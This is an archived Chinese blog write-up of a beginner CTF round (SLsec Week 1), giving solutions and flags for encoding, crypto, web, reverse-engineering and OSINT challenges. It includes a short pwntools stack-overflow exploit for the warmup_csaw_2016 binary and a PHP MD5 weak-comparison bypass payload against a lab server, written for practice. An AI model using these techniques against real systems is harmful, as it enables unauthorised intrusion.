---
title: SLsec Week1 Writeup
author: kanade-chan
blog_name: KanaDE Notes
blog_url: https://kanade-chan.top/
source_url: https://kanade-chan.top/ctf/SLsec%20Week1%20Writeup.html
published_at: '2026-10-08'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- SLsec
- Writeup
- CTF
summary: SLsec第一回合 wp MISC部分 Base++ Cyberchef from base85一键梭哈SLsec{ONSGSYLTNFRGI4LJMJRGE} Base的其他成员 Base91加密，找个工具一键梭哈SLsec{Hurry
  up and make progress!} Easy凯撒 偏移量7，SLsec...
license: 版权归原作者所有
content_hash: sha256:14662f68c6ff49c4afe40b8ebd195f7507f0fa83bb750864d739b344ad77fd24
---

> **原文标题**：SLsec Week1 Writeup
> **作者 / 博客**：kanade-chan（[KanaDE Notes](https://kanade-chan.top/)）
> **原文链接**：<https://kanade-chan.top/ctf/SLsec%20Week1%20Writeup.html>
> **发布日期**：2026-10-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[KanaDE](https://kanade-chan.top/)2026/10/8大约 4 分钟CTFWriteupMiscCTFWriteupSLsec

---

SLsec第一回合 wp

#

##

Cyberchef from base85一键梭哈SLsec{ONSGSYLTNFRGI4LJMJRGE}

##

Base91加密，找个工具一键梭哈SLsec{Hurry up and make progress!}

##

偏移量7，SLsec{bobououbbuoubkkaslsa}

##

RT，cyberchef一键梭哈。SLsec{zhe_ge_shi_base32}Q

##

同理。SLsec{hahahahahahahah}

##

类型：英语 计算机 SLsec{Zhe_Ge_Shi_Mang_Wen}

##

```python
from pwn import *
context(log_level=’debug’,arch=’amd64’, os=’linux’)
p=process(‘./warmup_csaw_2016’)
#p=remote(‘node5.buuoj.cn’,26098)
payload = b’A’*72
shell_address = 0x40060D
payload += p64(shell_address)
p.sendline(payload)
p.interactive()
```

RT，找个工具即可解密。SLsec{good!nice!}

##

零宽字符隐写。找工具解密。SLsec{zero_wide_encode}

##

看hint，是RC4加密。用cyberchef解密。

配置为：passphrase和input format都选hex，即可解密。SLsec{c2RiYWlzZm8gb2lib2RmYncgYnNi}

##

字频统计。用python写个脚本。

![](./images/01.webp)

#注：为了方便，将文件名改为了aaaa.txt

运行，即可得到flag。SLsec{8J9zhX3qR14a2WfQxwT0vY7N6yZj}

##

汉信码。找个工具解密即可。SLsec{5Y2t5nJ95olP5Yzu5Yd677lO}

##

缩小，往右下角挪，即可找到flag。SLsec{ABCD686H}

##

在第一个文章底部。SLsec{4df83f015d74bc7c15ebd45b4b6edf33ed1f2db8}

##

同ez_base64.

SLsec{aaa_CTF_YYDS!}

##

照着文件内容在键盘上比划一下就能得到字符串。SLsec{OCLSPTD}

##

Rot8000编码。SLsec{5L2g5piv5bCB6Zet55qEduasoeWTpuS8gem5hX}

##

熊曰加密。SLsec{ozybLJ9wqTMypvRk}

##

Ps拉回来。

![](./images/02.webp)

SLsec{Congratulations_on_seeing_it}

##

未知格式。Winhex看看文件头，是504B0304，是zip压缩包。重命名后解压，得到一张图片。再用winhex查看内容，发现flag在文件末。SLsec{Rq0AebQhQaHSMmTsnKpodxnRAcQFg9}

##

Ps拼一下即可得到完整二维码，扫描即可得到flag。SLsec{2r_Wei_Ma_pin_j1e}

##

RT，找个工具解密即可。SLsec{zhe_g1_sh1_she_hui_zhu_yi_bian_ma!!!!}

##

没啥说的。

#

##

已知n、d、c、e型。Python写个脚本一键梭哈。

![](./images/03.webp)

flag{20d6e2da95dcc1fa5f5432a436c4be18}

##

异或加密。写个脚本逆向一下即可。

![](./images/04.webp)

SLsec{X0R_and_python_1s_fun!!!}

##

两个base64。base解出来是一个表，提示basebase需要用到这个新表解密。Cyberchef套用一下即可。SLsec{H3ll0_CTF3r_w3lc0Me_t0_pdsu}

##

莫斯密码。解密一下即可。（柚子厨蒸鹅心）SLsec{CIALLO}（为什么不是0d000721）

##

Rabbit加密。密钥是carrot。SLsec{R4bb1t_1s_v4ry_Cute}

#

##

禁止爬虫访问，暗示存在robots.txt。直接访问。发现有两个路径禁止爬虫访问。直接访问hidden目录，得到flag。SLsec{well_done_spider}

##

查看源代码即可获得flag。SLsec{Welcome_T0_SLsec_Studio!}

##

Payload：<http://172.18.60.22:32982/?a=pdsu&b=SLsec>

SLsec{congratulations_you_solved_it_NICE!!}

##

给出了php源码。Name和password的Md5之间存在弱比较。Name需要get，password需要post。Burp？启动！

构造payload

url：<http://172.18.60.22:32983/?name=QNKCDZO>

请求头：

![](./images/05.webp)

发送，得到flag。SLsec{md5_weakness_and_regex_bypass}

#

##

还在GO! 没啥说的。

##

IDA打开，f5一下，得到flag。SLsec{1t is just 1ike a baby,ri9ht?}

##

IDA打开，直接得到flag。SLsec{RE_Welcome_you!}

##

同Ez签到。SLsec{this_Is_a_EaSyRe}

##

题目提示upx加壳。找个脱壳软件脱一下壳，然后用ida打开。翻找一下，发现byte_140022A0这个东西有猫腻。双击查看一下，是一些十六进制数字，猜测与ascii码有关。

写个python脚本翻译一下。

![](./images/06.webp)

![](./images/07.webp)

得到flag。将dIDAR改成SLsec即可。SLsec{Wow!Y0u_kn0w_4_l1ttl3_0f_UPX!}

##

程序丢进ida。Main函数指向了main_0函数。进去，看不懂，f5一下。

![](./images/08.webp)

Str2这个变量中的字符串会经过这样的操作。大致意思是：遍历str2的内容，如果发现“o”，则替换为“0”。

```c
sub_14001128F("%20s", Str1);
```

这个语句限制了输入的变量str1中字符串的长度为20个字符以内。

```c
v5 = j_strlen(Str2);
```

这个语句描述了str2变量中字符串的长度。

![](./images/09.webp)

这一个代码块，将输入的str1的内容与str2的内容进行对比，如果相同则提示正确，反之错误。那么，接下来我们只需知道str2这个字符串变量的内容是什么即可得到flag。

```asm
.data:000000014001C000 Str2            db '{hello_world}',0
```

这里定义了str2变量的内容，为’{hello_world}’。按照前面分析的逻辑，我们确信flag为’{hell0_w0rld}’。接下来进行验证。

命令行打开该程序，将’{hell0_w0rld}‘输入，提示正确，我们获得了flag。SLsec{hell0_w0rld}

#

##

图片下载下来，看一下详细信息，发现有一个经纬度坐标。

我们将度分秒转换成度，得到经度：118.5295277500° 纬度：24.7494277778°。

然后用地图软件的api，将经纬度输入进去，得到图片拍摄位置在福建省晋江市。

Flag为SLsec{FuJianSheng_JinJiangShi}

##

谷歌搜图一下，能找到相似图片。图片摄于须贺神社。浏览一下给出的图片，找到了被打码的内容，是野菜山下商店。因此flag为：SLsec{野菜山下商店}

最近更新: 2026/12/23 14:20

贡献者: NAC_PROMIX,kanaDE

[上一页

PWN入门浅记](/ctf/PWN%E5%85%A5%E9%97%A8%E6%B5%85%E8%AE%B0.html)[下一页

SLsec Week2 Affine](/ctf/SLsec%20Week2%20Affine.html)
